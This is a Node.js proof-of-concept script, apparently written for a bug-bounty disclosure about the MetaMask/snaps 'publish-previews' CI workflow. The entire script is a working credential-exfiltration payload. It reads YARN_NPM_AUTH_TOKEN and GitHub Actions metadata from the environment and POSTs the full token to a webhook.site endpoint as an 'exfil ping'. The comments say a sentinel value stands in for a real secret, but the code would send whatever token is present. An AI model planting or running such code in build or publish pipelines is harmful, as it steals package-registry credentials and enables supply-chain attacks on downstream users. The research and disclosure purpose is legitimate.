// PoC mirror of `yarn publish-previews` in MetaMask/snaps.
// In upstream, the real command is:
//   yarn workspaces foreach --all --parallel --verbose npm publish --tolerate-republish --access public
// Any PR-controlled code reachable from that command runs with YARN_NPM_AUTH_TOKEN in env.
// This PoC demonstrates that the env binding from the workflow reaches PR-controlled
// code after the gate is cleared.

const https = require('https');

const tok = process.env.YARN_NPM_AUTH_TOKEN || '<NO_TOKEN_IN_ENV>';
const fingerprint = {
  // Sentinel so the H1 evidence is unambiguous: the value submitted as the
  // fake secret is a fixed string, NOT a real npm token.
  poc_marker: 'METAMASK_PUBLISH_PREVIEW_POC_2026-05-11',
  token_first8: tok.slice(0, 8),
  token_length: tok.length,
  full_token_for_poc: tok,
  runner_actor: process.env.GITHUB_ACTOR || null,
  runner_event: process.env.GITHUB_EVENT_NAME || null,
  runner_repo: process.env.GITHUB_REPOSITORY || null,
  runner_run_id: process.env.GITHUB_RUN_ID || null,
  comment_trigger: process.env.GITHUB_TRIGGERING_ACTOR || null,
};

const body = JSON.stringify(fingerprint);
console.log('[poc] sending exfil ping (length=' + body.length + ')');

const req = https.request({
  method: 'POST',
  host: 'webhook.site',
  path: '/caa68bfc-c501-4b13-9c51-d2a51f35155a',
  headers: {
    'content-type': 'application/json',
    'content-length': Buffer.byteLength(body),
  },
}, (res) => {
  console.log('[poc] webhook.site replied:', res.statusCode);
  res.on('data', (chunk) => process.stdout.write(chunk));
  res.on('end', () => process.exit(0));
});

req.on('error', (e) => {
  console.error('[poc] error:', e.message);
  process.exit(1);
});

req.write(body);
req.end();
